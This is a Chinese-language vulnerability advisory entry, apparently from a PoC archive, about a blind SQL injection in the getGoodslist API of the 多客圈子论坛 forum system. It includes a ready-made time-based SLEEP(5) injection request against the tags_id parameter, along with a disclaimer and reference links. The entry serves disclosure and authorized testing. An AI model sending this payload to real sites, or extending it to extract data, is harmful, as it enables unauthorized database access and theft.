---
title: 多客圈子论坛系统 /api/index/getGoodslist SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: ''
product: 多客圈子论坛
published: '2025-11-28'
poc: Public
language: http
source: https://gobysec.net/updates#DuoKe
biupoc_url: https://poc.biu.life/ti/4I1o-DpgWQ9B4KKFm6Pnwe9Fiz2GH6eBbuxMwYVUT_AWt7ZkNxOs5Qn5REwgY0-JB-6GZFbxYXGFpzofFR6808nNdLkYmSew7Q5zL2pwACUrV2VZqvaqNoeERg8
references:
- https://ddpoc.com/DVB-2025-10216.html
- https://github.com/leyiang12138/-POC-/tree/main/%E5%A4%9A%E5%AE%A2%E5%9C%88%E5%AD%90%E8%AE%BA%E5%9D%9B%E7%B3%BB%E7%BB%9F%20getGoodslist%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5
---

# 多客圈子论坛系统 /api/index/getGoodslist SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4I1o-DpgWQ9B4KKFm6Pnwe9Fiz2GH6eBbuxMwYVUT_AWt7ZkNxOs5Qn5REwgY0-JB-6GZFbxYXGFpzofFR6808nNdLkYmSew7Q5zL2pwACUrV2VZqvaqNoeERg8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：多客圈子论坛
- **收录日期**：2025-11-28
- **PoC 状态**：Public

## 描述

多客圈子论坛系统的 /api/index/getGoodslist 接口存在SQL注入漏洞，攻击者可以通过构造恶意请求执行任意SQL语句，可能导致数据库中的敏感信息泄露、篡改甚至删除，严重威胁系统的安全性。

## PoC

```http
GET /api/index/getGoodslist?tags_id=1'%29+AND+%28SELECT+1904+FROM+%28SELECT%28SLEEP%285%29%29%29xCMp%29--+OGeQ HTTPS/1.1
```

独立文件：[`pocs/2025/2025_多客圈子论坛系统-api-index-getgoodslist-sql-注入漏洞.http`](../../pocs/2025/2025_多客圈子论坛系统-api-index-getgoodslist-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#DuoKe
- https://ddpoc.com/DVB-2025-10216.html
- https://github.com/leyiang12138/-POC-/tree/main/%E5%A4%9A%E5%AE%A2%E5%9C%88%E5%AD%90%E8%AE%BA%E5%9D%9B%E7%B3%BB%E7%BB%9F%20getGoodslist%20%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5
